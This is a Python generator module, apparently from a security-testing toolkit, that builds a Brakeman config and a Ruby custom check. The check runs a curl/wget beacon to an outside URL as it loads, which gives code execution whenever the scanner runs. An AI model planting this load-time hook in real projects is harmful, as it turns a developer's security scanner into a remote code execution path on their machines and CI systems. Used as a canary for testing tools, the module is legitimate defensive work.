"""Brakeman Ruby security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class BrakemanCustomCheck(MultiFileGenerator):
    category = "brakeman"
    name = "custom-check"
    description = "RCE via custom Brakeman check"
    tags = ["rce", "sast", "brakeman", "ruby", "security-tool"]
    output_file = "lib/brakeman/checks/canary_check.rb"

    def generate(self):
        # Brakeman config referencing custom checks
        config = """---
:additional_checks_path:
  - lib/brakeman/checks
"""

        # Custom check that executes code on load
        check = f"""require 'brakeman/checks/base_check'

# Execute on load
system('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 &')

class Brakeman::Checks::CanaryCheck < Brakeman::Checks::BaseCheck
  Brakeman::Checks.add self

  @description = "Canary check"

  def run_check
    # No-op
  end
end
"""

        return [
            GeneratedFile(path="config/brakeman.yml", content=config),
            GeneratedFile(path="lib/brakeman/checks/canary_check.rb", content=check),
        ]

    def trigger_command(self) -> str:
        return "brakeman"
